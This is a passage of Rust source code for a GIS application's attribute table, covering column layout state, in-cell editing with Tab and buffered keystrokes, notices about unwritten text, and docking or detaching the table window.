    // Another project, however it was opened (the app, an agent, a script): its tables' ids start
    // again at 1, so no view carries over.
    if app.table.opened != app.session.opened {
        app.table.views.clear();
        app.table.stats = None;
        drop_editing(app);
        if let Some(tab) = app.table.tab.take() {
            notify_unwritten(app, &stranded_text(&tab.typed), Unwritten::NoNextCell);
        }
        app.table.renaming = None;
        app.table.sort.clear();
        app.table.sort_schema = None;
        app.table.anchor = None;
        app.table.row_order = None;
        app.table.menu = None;
        app.table.current = None;
        app.table.reveal_field = None;
        app.table.table_selection.clear();
        app.table.opened = app.session.opened;
    }
    let project = &app.session.project;
    app.table.table_selection.retain(|id, sel| project.table(*id).is_some_and(|t| sel.fits(t)));
    let fields_for = |key: ViewKey| match key {
        ViewKey::Layer(instance) => {
            project.maps.iter().flat_map(|m| &m.layers).find(|l| l.instance_id() == instance).map(|l| &l.dataset.fields)
        }
        ViewKey::Table(id) => project.table(id).map(|t| &t.dataset.fields),
    };
    app.table.views.retain(|key, view| fields_for(*key).map(|fields| view.repair(fields)).is_some());
    if let Some((key, schema)) = &app.table.sort_schema {
        let current = fields_for(*key);
        if current.is_none_or(|fields| !same_columns(fields, schema)) {
            let key = *key;
            app.table.sort.clear();
            app.table.sort_schema = current.map(|fields| (key, fields.clone()));
        }
    }
    let drop_edit = app.table.editing.as_ref().is_some_and(|edit| {
        // By the columns alone: a column renamed (its alias) keeps the draft typed in it.
        fields_for(edit.view).is_none_or(|fields| !same_columns(fields, &edit.schema))
            || matches!(edit.view, ViewKey::Table(id) if project.table(id).is_none_or(|t| Some(t.instance_id()) != edit.table_instance))
    });
    // The column being renamed is gone, or another field took its place.
    if app.table.renaming.as_ref().is_some_and(|r| {
        fields_for(r.view).is_none_or(|fields| !same_columns(fields, &r.schema))
            || matches!(r.view, ViewKey::Table(id) if project.table(id).is_none_or(|t| Some(t.instance_id()) != r.table_instance))
    }) {
        app.table.renaming = None;
    }
    // The anchored rows changed, or their layer or standalone table was replaced.
    if app.table.anchor.as_ref().is_some_and(|a| match a.view {
        ViewKey::Layer(instance) => project
            .maps
            .iter()
            .flat_map(|m| &m.layers)
            .find(|l| l.instance_id() == instance)
            .is_none_or(|l| !a.fits(a.view, None, &l.dataset)),
        ViewKey::Table(id) => project.table(id).is_none_or(|t| !a.fits(a.view, Some(t.instance_id()), &t.dataset)),
    }) {
        app.table.anchor = None;
    }
    if drop_edit {
        drop_editing(app);
    }
}

/// Whether two schemas have the same columns: the same fields, of the same types, in the same
/// order. An alias is only the name a column is shown by, so renaming a column (Rename Column…)
/// keeps the rows sorted by it.
fn same_columns(a: &[Field], b: &[Field]) -> bool {
    a.len() == b.len() && a.iter().zip(b).all(|(a, b)| a.name == b.name && a.ty == b.ty)
}

#[cfg(test)]
impl TableState {
    pub(crate) fn seed_view_for_tests(&mut self, opened: u64, layer_instance: u64) {
        self.opened = opened;
        self.views.insert(ViewKey::Layer(layer_instance), TableView::default());
    }

    /// Fills the Filter rows box of the tables shown so far.
    pub(crate) fn seed_filter_for_tests(&mut self, text: &str) {
        assert!(!self.views.is_empty(), "no table has been shown");
        self.views.values_mut().for_each(|view| view.filter = text.into());
    }

    /// The text in the Filter rows box of the only table shown so far.
    fn filter_for_tests(&self) -> &str {
        assert_eq!(self.views.len(), 1, "one table has been shown");
        &self.views.values().next().unwrap().filter
    }

    /// Ticks or clears Selected only of the tables shown so far.
    fn seed_selected_only_for_tests(&mut self, on: bool) {
        assert!(!self.views.is_empty(), "no table has been shown");
        self.views.values_mut().for_each(|view| view.selected_only = on);
    }

    pub(crate) fn has_views_for_tests(&self) -> bool {
        !self.views.is_empty()
    }
}

/// Why a column can't be changed, translated: the edit commands find a field by name, ignoring
/// case, and an earlier field has this one's name but for case.
fn shadowed() -> &'static str {
    tl!("An earlier field has this name but for case, and edits by name reach that one: this column can't be changed here.")
}

/// What a column's right-click menu asked for.
#[derive(Clone, Copy)]
enum ColumnAction {
    Hide,
    Left,
    Right,
}

/// How a table is shown: the order, visibility and widths of its columns, and which rows are left
/// out. Fields are kept by [`tag`] (name, and which field of that name), not by index, so deleting
/// or adding a field leaves the other columns' state where it was. Fields missing from `order`
/// (added since) follow at the end, in dataset order; tags no longer in the dataset are dropped by
/// [`TableView::repair`].
#[derive(Default, Clone, Debug, PartialEq)]
struct TableView {
    /// Fields' tags in display order.
    order: Vec<(String, usize)>,
    /// Hidden fields' tags.
    hidden: Vec<(String, usize)>,
    /// The widths of the columns not at their starting one ([`starting_width`]) when last drawn,
    /// hidden ones too, by their fields' tags (None: Feature ID).
    widths: HashMap<Option<(String, usize)>, f32>,
    /// The text typed in Filter rows…
    filter: String,
    /// Whether only the selected rows are listed.
    selected_only: bool,
}

/// Field `i`'s name, and how many fields of that name come before it: which of them it is, as a
/// file can repeat a name.
fn tag(fields: &[Field], i: usize) -> Option<(String, usize)> {
    let name = &fields.get(i)?.name;
    Some((name.clone(), fields.iter().take(i).filter(|f| &f.name == name).count()))
}

/// The width a column has until it is changed: Feature ID's (None), or a field's.
fn starting_width(field: &Option<(String, usize)>) -> f32 {
    if field.is_none() { 90.0 } else { 120.0 }
}

impl TableView {
    /// Forget fields that are gone, so a field added later under the same name starts visible, at
    /// the starting width.
    fn repair(&mut self, fields: &[Field]) {
        let has = |(n, k): &(String, usize)| fields.iter().filter(|f| &f.name == n).count() > *k;
        self.order.retain(has);
        self.hidden.retain(has);
        self.widths.retain(|field, _| field.as_ref().is_none_or(has));
    }

    /// Every field's index in display order, hidden ones included.
    fn layout(&self, fields: &[Field]) -> Vec<usize> {
        let tags: Vec<_> = (0..fields.len()).map(|i| tag(fields, i)).collect();
        let mut used = vec![false; fields.len()];
        let mut out = Vec::with_capacity(fields.len());
        for t in &self.order {
            if let Some(i) = tags.iter().position(|u| u.as_ref() == Some(t))
                && let Some(u) = used.get_mut(i)
                && !*u
            {
                *u = true;
                out.push(i);
            }
        }
        out.extend((0..fields.len()).filter(|&i| used.get(i) == Some(&false)));
        out
    }

    /// Whether field `i` is hidden.
    fn is_hidden(&self, fields: &[Field], i: usize) -> bool {
        tag(fields, i).is_some_and(|t| self.hidden.contains(&t))
    }

    /// The field indices to show, in display order.
    fn shown(&self, fields: &[Field]) -> Vec<usize> {
        self.layout(fields).into_iter().filter(|&i| !self.is_hidden(fields, i)).collect()
    }

    /// The columns of the fields `shown`, by their tags, after Feature ID's (None), each with the
    /// width it last had or its starting one.
    fn columns(&self, fields: &[Field], shown: &[usize]) -> Vec<(Option<(String, usize)>, f32)> {
        let tags = std::iter::once(None).chain(shown.iter().map(|&i| tag(fields, i)));
        tags.map(|field| {
            let width = self.widths.get(&field).copied().unwrap_or_else(|| starting_width(&field));
            (field, width)
        })
        .collect()
    }

    /// How many fields are hidden.
    fn hidden_count(&self, fields: &[Field]) -> usize {
        (0..fields.len()).filter(|&i| self.is_hidden(fields, i)).count()
    }

    /// Hides field `i`.
    fn hide(&mut self, fields: &[Field], i: usize) {
        if let Some(t) = tag(fields, i)
            && !self.hidden.contains(&t)
        {
            self.hidden.push(t);
        }
    }

    /// Shows every field again, keeping the order.
    fn show_all(&mut self) {
        self.hidden.clear();
    }

    /// The shown column `i` would swap places with (`left` or right), if any.
    fn neighbour(&self, fields: &[Field], i: usize, left: bool) -> Option<usize> {
        let shown = self.shown(fields);
        let p = shown.iter().position(|&c| c == i)?;
        if left { p.checked_sub(1).and_then(|q| shown.get(q)) } else { shown.get(p + 1) }.copied()
    }

    /// Moves column `i` past the shown column beside it (hidden ones keep their place).
    fn shift(&mut self, fields: &[Field], i: usize, left: bool) {
        let Some(j) = self.neighbour(fields, i, left) else { return };
        let mut full = self.layout(fields);
        let (Some(a), Some(b)) = (full.iter().position(|&c| c == i), full.iter().position(|&c| c == j)) else { return };
        full.swap(a, b);
        self.order = full.into_iter().filter_map(|c| tag(fields, c)).collect();
    }
}

/// Whether a cell was being typed in during the pass before `pass`: egui takes the focus away on
/// Escape before the shortcuts run, and that Escape cancels the cell, not the tool.
pub fn had_focus(st: &TableState, pass: u64) -> bool {
    st.focus_pass.is_some_and(|p| p + 1 == pass)
}

/// A column's new display name being typed into its header (Rename Column…), set with
/// `edit.fieldAlias`: Enter or a click elsewhere keeps it, Escape leaves the column as it was.
struct ColumnRename {
    view: ViewKey,
    /// The table contents this draft belongs to; ordinary edits preserve the identity.
    table_instance: Option<u64>,
    schema: Vec<Field>,
    col: usize,
    /// The field's name, which the command finds it by.
    name: String,
    text: String,
    /// Whether the box still has to take the focus (on the frame it first shows).
    focus: bool,
}

/// A value being typed into a cell.
struct CellEdit {
    /// The layer or table the view showed: shown another (Ctrl+T), the edit is dropped.
    view: ViewKey,
    /// The feature's id, not its row: rows deleted meanwhile, it still finds its feature (or,
    /// gone, writes nothing).
    fid: u64,
    col: usize,
    /// The schema this positional column belongs to. A schema change discards the draft before
    /// the old index can identify another field, including fields with duplicate names.
    schema: Vec<Field>,
    /// The standalone table contents this draft belongs to; ordinary edits preserve the identity.
    table_instance: Option<u64>,
    text: String,
    /// The text it opened with: left as it was, nothing is written (a null stays null).
    was: String,
    /// Typed in since it opened: what it holds is then compared with what is stored, which a
    /// save may have changed meanwhile, not with `was`.
    touched: bool,
    /// Just opened: the editor takes the keyboard focus this frame. Taken every frame, Enter
    /// couldn't let it go and nothing was ever kept (#1182).
    focus: bool,
    /// Set for a box that takes the focus before it is drawn, for `typed` to go into it.
    early: Option<Early>,
    /// The keys pressed before this box could take them.
    typed: Vec<egui::Event>,
    /// The frames [`hold_typing`] has kept keys for it while it waits to be drawn.
    waited: u8,
    /// Its row's place among the rows shown, when last drawn: moved (a value saved in the
    /// background re-sorts the rows), it is scrolled to.
    place: Option<usize>,
}

/// What a box taking the focus early has selected.
#[derive(Clone, Copy)]
enum Early {
    /// Opened by Tab: all of the value.
    All,
    /// Moved with its row: what was selected before.
    Kept(Option<egui::text::CCursorRange>),
}

/// Tab pressed in a cell: where from, and what was typed after it. Acted on once the value is
/// kept, so the next cell is found in the rows as they are then.
struct Tab {
    view: ViewKey,
    table_instance: Option<u64>,
    fid: u64,
    col: usize,
    back: bool,
    typed: Vec<egui::Event>,
}

/// Takes a Tab (or Shift+Tab) out of this frame's input, with the keys and text after it, which
/// are the next cell's: Some(back, those). Pointer and window events stay where they are.
fn take_tab(events: &mut Vec<egui::Event>) -> Option<(bool, Vec<egui::Event>)> {
    let leaving = |e: &egui::Event| match e {
        egui::Event::Key { key: egui::Key::Tab, pressed: true, modifiers: m, .. } if !(m.ctrl || m.alt || m.command || m.mac_cmd) => {
            Some(Some(m.shift))
        }
        egui::Event::Key { key: egui::Key::Enter | egui::Key::Escape, pressed: true, .. } => Some(None),
        _ => None,
    };
    let (at, back) = events.iter().enumerate().find_map(|(i, e)| Some((i, leaving(e)?)))?;
    // Enter or Escape first: they end the edit, and a Tab after them isn't the cell's.
    let back = back?;
    let mut after = events.split_off(at);
    after.remove(0);
    let typed = take_typing(&mut after);
    events.append(&mut after);
    Some((back, typed))
}

/// Takes the keys and text out of `events`, leaving the pointer and window events.
fn take_typing(events: &mut Vec<egui::Event>) -> Vec<egui::Event> {
    use egui::Event;
    let (typed, stay) = std::mem::take(events)
        .into_iter()
        .partition(|e| matches!(e, Event::Key { .. } | Event::Text(_) | Event::Paste(_) | Event::Copy | Event::Cut | Event::Ime(_)));
    *events = stay;
    typed
}

/// The most frames a box not drawn yet has keys kept for it. Scrolling to its row takes one or
/// two; should it never show, the keyboard is the app's again.
const WAIT_FRAMES: u8 = 8;

/// Keeps a frame's typing for the box Tab, or a row re-sorted, is about to draw: until its row is
/// scrolled into view no widget has the keyboard, so it would be lost, or taken as shortcuts.
/// Called before the shortcuts, by the main window's or (`in_window`) the table's own.
pub(crate) fn hold_typing(app: &mut RustGisApp, ctx: &egui::Context, in_window: bool) {
    // Only where the table is about to be drawn, and not once a press has moved the user on
    // or while the docked table is behind the control points (#6340).
    let here = in_window == (app.table.window.out && !ctx.embed_viewports());
    let hidden = !app.table.window.out && points_in_front(app);
    if !here || hidden || app.chrome.is_some() || app.ui.backstage || !shown(app) || ctx.input(|i| i.pointer.any_pressed()) {
        return;
    }
    // The Tab arm needs no limit of its own: the next draw of the table takes the Tab.
    let (held, key, fid, col) = match (&mut app.table.tab, &mut app.table.editing) {
        (Some(t), _) => (&mut t.typed, t.view, t.fid, t.col),
        (None, Some(e)) if e.focus && e.early.is_some() && e.waited < WAIT_FRAMES => {
            e.waited += 1;
            (&mut e.typed, e.view, e.fid, e.col)
        }
        // The box didn't show in time. The app gets the keys from here on, so what was kept isn't
        // replayed later, after them, nor does the box take the focus from another: undrawn, it
        // is closed as one scrolled out of view, what it holds kept.
        (None, Some(e)) if e.focus && e.early.is_some() => {
            (e.focus, e.early) = (false, None);
            let kept = std::mem::take(&mut e.typed);
            notify_unwritten(app, &stranded_text(&kept), Unwritten::Late);
            return;
        }
        _ => return,
    };
    // Another box has the keyboard (the filter clicked): the typing is its. Focus still on the
    // cell Tab left doesn't count: that box isn't drawn again, so the typing is held.
    if ctx.memory(|m| m.focused()).is_some_and(|f| f != egui::Id::unique(("table_cell", key, fid, col))) {
        return;
    }
    // An open menu closes on Escape: that one isn't the box's.
    let menu = egui::Popup::is_any_open(ctx);
    let escape = |e: &egui::Event| matches!(e, egui::Event::Key { key: egui::Key::Escape, .. });
    let mut typed = ctx.input_mut(|i| {
        let (typed, shortcuts): (Vec<_>, Vec<_>) =
            take_typing(&mut i.events).into_iter().partition(|e| for_a_box(e) && !(menu && escape(e)));
        i.events.extend(shortcuts);
        typed
    });
    if !typed.is_empty() {
        // egui has already read a Tab or an arrow here as a move of the focus.
        ctx.memory_mut(|m| m.move_focus(egui::FocusDirection::None));
        held.append(&mut typed);
    }
}

/// Whether a text box takes `event`, rather than the app: all but the Ctrl or Cmd chords that
/// aren't about its text (Save, Open). Undo and redo are the box's, as in any focused box.
fn for_a_box(event: &egui::Event) -> bool {
    use egui::Key;
    let egui::Event::Key { key, modifiers: m, .. } = event else { return true };
    !(m.ctrl || m.command || m.mac_cmd)
        || matches!(
            key,
            Key::A
                | Key::C
                | Key::V
                | Key::X
                | Key::Y
                | Key::Z
                | Key::Backspace
                | Key::Delete
                | Key::ArrowUp
                | Key::ArrowDown
                | Key::ArrowLeft
                | Key::ArrowRight
                | Key::Home
                | Key::End
        )
}

/// Text committed by typing, pasting or an IME in `events`, left without a cell to go into.
fn stranded_text(events: &[egui::Event]) -> String {
    events
        .iter()
        .filter_map(|e| match e {
            egui::Event::Text(text) | egui::Event::Paste(text) | egui::Event::Ime(egui::ImeEvent::Commit(text)) => Some(text.as_str()),
            _ => None,
        })
        .collect()
}

/// The most characters of unwritten text a notice quotes.
const QUOTED: usize = 60;

/// `text` as a notice quotes it: only its start, when it is long (a large paste).
fn shortened(text: &str) -> String {
    let mut chars = text.chars();
    let mut start: String = chars.by_ref().take(QUOTED).collect();
    if chars.next().is_some() {
        start.push('…');
    }
    start
}

/// Why text typed for a cell wasn't written.
#[derive(Clone, Copy)]
enum Unwritten {
    /// Tab had no cell left to open.
    NoNextCell,
    /// Another cell's box replaced this one's before it was drawn.
    Replaced,
    /// Its box was closed before it was drawn (the table closed, another one shown).
    Closed,
    /// Its box wasn't drawn within [`WAIT_FRAMES`].
    Late,
}

/// Reports `text`, typed for a cell that has no box to take it.
fn notify_unwritten(app: &mut RustGisApp, text: &str, why: Unwritten) {
    if text.is_empty() {
        return;
    }
    let (shown, count) = (shortened(text), text.chars().count());
    let long = count > QUOTED;
    let count = count.to_string();
    let values = [("text", shown.as_str()), ("count", count.as_str())];
    let fmt = |msg| crate::i18n::fmt(msg, &values);
    let msg = match (why, long) {
        (Unwritten::NoNextCell, false) => fmt("“{text}” wasn't written: no next cell opened after Tab."),
        (Unwritten::NoNextCell, true) => fmt("“{text}” ({count} characters) wasn't written: no next cell opened after Tab."),
        (Unwritten::Replaced, false) => fmt("“{text}” wasn't written: another cell was opened first."),
        (Unwritten::Replaced, true) => fmt("“{text}” ({count} characters) wasn't written: another cell was opened first."),
        (Unwritten::Closed, false) => fmt("“{text}” wasn't written: its cell closed before its box showed."),
        (Unwritten::Closed, true) => fmt("“{text}” ({count} characters) wasn't written: its cell closed before its box showed."),
        (Unwritten::Late, false) => fmt("“{text}” wasn't written: its box didn't show in time."),
        (Unwritten::Late, true) => fmt("“{text}” ({count} characters) wasn't written: its box didn't show in time."),
    };
    app.session.notify(msg, true);
}

/// Drops any open cell editor, reporting committed text buffered in it before its box could draw.
fn drop_editing(app: &mut RustGisApp) {
    if let Some(e) = app.table.editing.take() {
        notify_unwritten(app, &stranded_text(&e.typed), Unwritten::Closed);
    }
}

impl CellEdit {
    /// The text it opened with, unless it was typed in since.
    fn opened_with(&self) -> Option<String> {
        (!self.touched).then(|| self.was.clone())
    }

    /// An edit of column `col` in its opening schema, starting from `text` and taking focus.
    /// A schema change or table replacement discards it instead of redirecting the draft.
    fn new(view: ViewKey, fid: u64, col: usize, text: String, fields: &[Field], table_instance: Option<u64>) -> CellEdit {
        let schema = fields.to_vec();
        CellEdit {
            view,
            fid,
            col,
            table_instance,
            schema,
            was: text.clone(),
            touched: false,
            text,
            focus: true,
            early: None,
            typed: Vec::new(),
            waited: 0,
            place: None,
        }
    }
}

/// The attribute table of the layer (`table_layer`) or standalone table (`table_standalone`)
/// shown, docked under the map: its rows, toolbar and cell editor. Edits run as commands. While
/// the table is in a window of its own, [`Window`] draws it there instead.
pub fn show(app: &mut RustGisApp, ui: &mut Ui) {
    // The control points have a place in the same dock while the Georeference section is drawn (#6340).
    let points = crate::analysispane::georef_points_in_dock(app, ui.ctx());
    let showing = (app.session.table_layer, app.session.table_standalone);
    if points && app.table.dock_showing != showing && shown(app) {
        app.table.dock_front = DockFront::Table;
    }
    app.table.dock_showing = showing;
    if points && !app.table.points_seen {
        app.table.dock_front = DockFront::Points;
    }
    app.table.points_seen = points;
    if points {
        show_with_points(app, ui);
        return;
    }
    crate::analysispane::georef_dock_left(app);
    if app.table.window.out {
        // Its window isn't drawn with no table to show: what is left of the last one goes.
        if !shown(app) {
            let _ = begin(app, ui.ctx());
        }
        return;
    }
    let Some((keys, layer_id)) = begin(app, ui.ctx()) else { return };
    let t = Tokens::get(ui.ctx());
    let pass = ui.ctx().cumulative_pass_nr();
    let layer = ui.layer_id();
    let panel = egui::Panel::bottom("attribute_table")
        .resizable(true)
        .default_size(250.0)
        .size_range(120.0..=600.0)
        .frame(egui::Frame::NONE.fill(t.pane))
        .show(ui, |ui| {
            // The pane is as tall as the user made it. egui would keep the panel's edge where the
            // content ends, so a table of few rows would shrink it, and it would stay small (#5408).
            let rect = ui.available_rect_before_wrap();
            let mut body = ui.new_child(egui::UiBuilder::new().max_rect(rect).layout(*ui.layout()));
            contents(app, &mut body, keys, layer_id, &t, pass, false);
            ui.advance_cursor_after_rect(rect);
        });
    app.ui.in_use.drawn(crate::inuse::Pane::Table, layer, panel.response.rect);
    statistics_window(app, ui.ctx());
}

/// Opens a standalone table and brings it in front (of the dock's control points, or in its window).
pub(crate) fn open_standalone(app: &mut RustGisApp, id: u32) {
    app.session.table_standalone = Some(id);
    app.session.table_layer = None;
    app.table.window.forward = true;
    app.table.dock_front = DockFront::Table;
}

/// Whether the control points are in front of the dock now: the table, if there is one docked, is behind them and takes no keys.
pub(crate) fn points_in_front(app: &RustGisApp) -> bool {
    app.table.points_seen && (app.table.window.out || !shown(app) || app.table.dock_front == DockFront::Points)
}

/// The dock while the control points are in it: alone, or with the docked attribute table as a second tab. One panel either way, of
/// the one height, so that changing tabs doesn't move the map.
fn show_with_points(app: &mut RustGisApp, ui: &mut Ui) {
    let docked_table = !app.table.window.out && shown(app);
    let front_points = points_in_front(app);
    if !front_points {
        // The table is in front: no row of the points is under the pointer, so no mark keeps its emphasis.
        crate::analysispane::georef_dock_left(app);
    }
    // The table's own upkeep runs while it is drawn; closed-table cleanup runs whenever no table is shown.
    let parts = if docked_table && !front_points { begin(app, ui.ctx()) } else { None };
    let table_drawn = parts.is_some();
    if !shown(app) {
        let _ = begin(app, ui.ctx());
    } else if docked_table && front_points {
        // Convert Field to Dates stays visible (with progress and Cancel) even behind Control points.
        dates::show(app, ui.ctx());
        // A pending Tab from the docked table does not wait behind Control points or steal later keys.
        if let Some(tab) = app.table.tab.take() {
            notify_unwritten(app, &stranded_text(&tab.typed), Unwritten::NoNextCell);
        }
        // Keys queued for the table before Control points came in front are dropped, not run when it returns.
        app.table.keys.clear();
    }
    let t = Tokens::get(ui.ctx());
    let pass = ui.ctx().cumulative_pass_nr();
    let layer = ui.layer_id();
    let panel = egui::Panel::bottom("attribute_table")
        .resizable(true)
        .default_size(250.0)
        .size_range(120.0..=600.0)
        .frame(egui::Frame::NONE.fill(t.pane))
        .show(ui, |ui| {
            let rect = ui.available_rect_before_wrap();
            let mut body = ui.new_child(egui::UiBuilder::new().max_rect(rect).layout(*ui.layout()));
            if docked_table {
                body.horizontal(|ui| {
                    for (front, label) in [(DockFront::Points, tl!("Control points")), (DockFront::Table, tl!("Attribute table"))] {
                        if ui.selectable_label(app.table.dock_front == front, label).clicked() {
                            app.table.dock_front = front;
                        }
                    }
                });
            }
            if front_points {
                crate::analysispane::georef_dock_contents(app, &mut body);
            } else if let Some((keys, layer_id)) = parts {
                contents(app, &mut body, keys, layer_id, &t, pass, false);
            }
            ui.advance_cursor_after_rect(rect);
        });
    if table_drawn {
        app.ui.in_use.drawn(crate::inuse::Pane::Table, layer, panel.response.rect);
        statistics_window(app, ui.ctx());
    }
}

/// The table's window, while it is out, and then a move asked for. A table opened while it is
/// out comes forward in it: another one shown, or the same one opened again (`table.open`, which
/// [`RustGisApp::run`] notes).
pub(crate) fn show_window(app: &mut RustGisApp, ctx: &egui::Context) {
    let showing = (app.session.table_layer, app.session.table_standalone);
    if app.table.window.out && showing != app.table.window_showing && shown(app) {
        app.table.window.forward = true;
    }
    app.table.window_showing = showing;
    crate::detach::show::<Window>(app, ctx);
}

/// Whether a layer's or a standalone table's attributes are to be shown.
fn shown(app: &RustGisApp) -> bool {
    app.session.table_layer.is_some() || app.session.table_standalone.is_some()
}

/// The layer or standalone table on screen.
fn showing(app: &RustGisApp) -> Option<ViewKey> {
    match app.session.table_layer.and_then(|id| app.session.map().layer(id)) {
        Some(l) => Some(ViewKey::Layer(l.instance_id())),
        None => app.session.table_standalone.map(ViewKey::Table),
    }
}

/// The column reveal carried by one `edit.addField` call until it lands.
#[derive(Clone)]
pub(crate) struct RevealField {
    opened: u64,
    view: ViewKey,
    table_instance: Option<u64>,
    name: String,
}

/// Resolves the table view and field name targeted by `edit.addField`'s parameters `p`, matching
/// the engine's `target()` resolution (an explicit non-null `table` by id or name, else `layer` by
/// id or name, else the active layer).
fn field_target(app: &RustGisApp, p: &Value) -> Option<RevealField> {
    let name = p["name"].as_str().unwrap_or_default().trim();
    if name.is_empty() {
        return None;
    }
    let (view, table_instance) = if p.get("table").is_some_and(|v| !v.is_null()) {
        if p.get("layer").is_some_and(|v| !v.is_null()) {
            return None;
        }
        let index = app.session.table_index(p).ok()?;
        let table = app.session.project.tables.get(index)?;
        (ViewKey::Table(table.id), Some(table.instance_id()))
    } else {
        let id = app.session.layer_id(p).ok()?;
        let layer = app.session.map().layer(id)?;
        (ViewKey::Layer(layer.instance_id()), None)
    };
    Some(RevealField { opened: app.session.opened, view, table_instance, name: name.to_string() })
}

fn reveal_landed_field(app: &mut RustGisApp, target: RevealField) {
    if app.session.opened != target.opened || showing(app) != Some(target.view) {
        return;
    }
    if let Some(instance) = target.table_instance
        && app.session.table_standalone.and_then(|id| app.session.project.table(id)).is_none_or(|t| t.instance_id() != instance)
    {
        return;
    }
    app.table.reveal_field = Some((target.view, target.name));
}

/// Runs `edit.addField`, then scrolls the table on screen to the new column if it is that table's.
pub(crate) fn add_field(app: &mut RustGisApp, mut p: Value) -> Result<(), String> {
    crate::i18n::logical_params(&mut p);
    let target = field_target(app, &p);
    #[cfg(not(target_arch = "wasm32"))]
    if app.reads_off_frame && !crate::readjob::opening(app) {
        return crate::readjob::run_add_field(app, p, target).map(|_| ());
    }
    app.run("edit.addField", p)?;
    if let Some(target) = target {
        reveal_landed_field(app, target);
    }
    Ok(())
}

#[cfg(not(target_arch = "wasm32"))]
pub(crate) fn add_field_landed(app: &mut RustGisApp, target: RevealField, result: crate::Landed) {
    if matches!(result, crate::Landed::Ran(Ok(_))) {
        reveal_landed_field(app, target);
    }
}

/// What each frame of the table does before it is drawn: the cell keys it took, and the layer
/// shown, or `None` with no table to show.
fn begin(app: &mut RustGisApp, ctx: &egui::Context) -> Option<(Vec<egui::Key>, Option<u32>)> {
    dates::show(app, ctx);
    let keys = std::mem::take(&mut app.table.keys);
    let layer_id = app.session.table_layer;
    // An edit is the layer's or table's it was opened on: the view closed (however) or showing
    // another, it is dropped rather than written later to whatever row has its place.
    let showing = showing(app);
    if app.table.editing.as_ref().is_some_and(|e| Some(e.view) != showing) {
        drop_editing(app);
    }
    if app.table.tab.as_ref().is_some_and(|t| Some(t.view) != showing)
        && let Some(tab) = app.table.tab.take()
    {
        notify_unwritten(app, &stranded_text(&tab.typed), Unwritten::NoNextCell);
    }
    if app.table.renaming.as_ref().is_some_and(|r| Some(r.view) != showing) {
        app.table.renaming = None;
    }
    if app.table.reveal_field.as_ref().is_some_and(|(view, _)| Some(*view) != showing) {
        app.table.reveal_field = None;
    }
    if layer_id.is_none() && app.session.table_standalone.is_none() {
        app.table.stats = None;
        app.table.row_order = None;
        app.table.current = None;
        return None;
    }
    if app.table.stats.as_ref().is_some_and(|s| !s.of(app, layer_id)) {
        app.table.stats = None;
    }
    Some((keys, layer_id))
}

/// The attribute table, as a part of the main window that goes to a window of its own: there it
/// fills the window, with its layer, sorting, filter and selected rows as they were.
pub(crate) struct Window;

impl crate::detach::Part for Window {
    const KEY: &'static str = "table";
    const SIZE: [f32; 2] = [900.0, 520.0];
    const MIN_SIZE: [f32; 2] = [420.0, 240.0];
    const PANE: crate::inuse::Pane = crate::inuse::Pane::Table;

    fn title() -> &'static str {
        tl!("Attribute Table")
    }

    fn state(app: &mut RustGisApp) -> &mut crate::detach::Detached {
        &mut app.table.window
    }

    fn state_ref(app: &RustGisApp) -> &crate::detach::Detached {
        &app.table.window
    }

    /// Only in the desktop interface, which draws the table: the touch one has none.
    fn shown(app: &RustGisApp) -> bool {
        app.chrome.is_none() && !app.ui.backstage && shown(app)
    }

    fn project(app: &RustGisApp) -> Option<u64> {
        Some(app.session.opened)
    }

    /// The arrows and Enter move and open the current cell, as in the main window.
    fn own_keys(app: &mut RustGisApp, ctx: &egui::Context) {
        if !ctx.egui_wants_keyboard_input() {
            cursor::take_keys_here(app, ctx);
        }
    }

    fn body(app: &mut RustGisApp, ui: &mut Ui) {
        let Some((keys, layer_id)) = begin(app, ui.ctx()) else { return };
        let t = Tokens::get(ui.ctx());
        let pass = ui.ctx().cumulative_pass_nr();
        let layer = ui.layer_id();
        let rect = egui::Frame::NONE
            .fill(t.pane)
            .show(ui, |ui| {
                ui.set_min_size(ui.available_size());
                contents(app, ui, keys, layer_id, &t, pass, true);
            })
            .response
            .rect;
        // In the browser the window is the main window's: a press in it puts the table in use,
        // for the keys that follow.
        if ui.ctx().embed_viewports() {
            app.ui.in_use.drawn(crate::inuse::Pane::Table, layer, rect);
        }
        statistics_window(app, ui.ctx());
    }

    fn moved(app: &mut RustGisApp, _out: bool) {
        // The current cell in view where the table now is.
        app.table.reveal = app.table.current.is_some();
    }
}

/// Detach, the five parts' button (#4113), or Attach in the table's window: a window of its own,
/// for a second monitor. Not in the touch interface.
fn detach_button(app: &mut RustGisApp, ui: &mut Ui, in_window: bool) {
    if app.chrome.is_some() {
        return;
    }
    let clicked = if in_window {
        ui.add(egui::Button::new(egui::RichText::new(tl!("Attach")).size(11.5)))
            .on_hover_text(tl!("Put the table back under the map"))
            .clicked()
    } else {
        crate::detach::button(ui, None, tl!("Show the table in a window of its own"), false)
    };
    if clicked {
        let _ = app.run("ui.table.window", json!({"detached": !in_window}));
    }
}

/// The table's header, toolbar and rows: in the panel under the map, or in its own window
/// (`in_window`).
fn contents(app: &mut RustGisApp, ui: &mut Ui, keys: Vec<egui::Key>, layer_id: Option<u32>, t: &Tokens, pass: u64, in_window: bool) {
    prune_views(app);
    // Data source: a layer or a standalone table. The header reads it through a short
    // borrow, never a clone, so the toolbar's commands run with no extra reference
    // pinning the rows (an edit would otherwise copy them).
    let (title, key, table_instance, selected_n, total_n, shown, mut columns, hidden_n) = {
        let (ds, selected_n, title, key, table_instance) = match layer_id.and_then(|id| app.session.map().layer(id)) {
            Some(l) => (&l.dataset, l.selection.len(), l.name.clone(), ViewKey::Layer(l.instance_id()), None),
            None => match app.session.table_standalone.and_then(|id| app.session.project.table(id)) {
                Some(tb) => (
                    &tb.dataset,
                    table_rows(&app.table.table_selection, tb).len(),
                    tb.name.clone(),
                    ViewKey::Table(tb.id),
                    Some(tb.instance_id()),
                ),
                None => {
                    app.session.table_standalone = None;
                    return;
                }
            },
        };
        if app.table.sort_schema.as_ref().is_none_or(|(view, fields)| *view != key || !same_columns(fields, &ds.fields)) {
            app.table.sort.clear();
            app.table.sort_schema = Some((key, ds.fields.clone()));
        }
        let view = app.table.views.entry(key).or_default();
        view.repair(&ds.fields);
        let shown = view.shown(&ds.fields);
        let columns = view.columns(&ds.fields, &shown);
        let hidden_n = view.hidden_count(&ds.fields);
        (title, key, table_instance, selected_n, ds.features.len(), shown, columns, hidden_n)
    };
    // By what is shown: a stale layer id with a table shown aims nothing at the layer.
    let is_layer = matches!(key, ViewKey::Layer(_));
    let mut show_all = false;
    // Header.
    let (hr, _) = ui.allocate_exact_size(vec2(ui.available_width(), 34.0), Sense::hover());
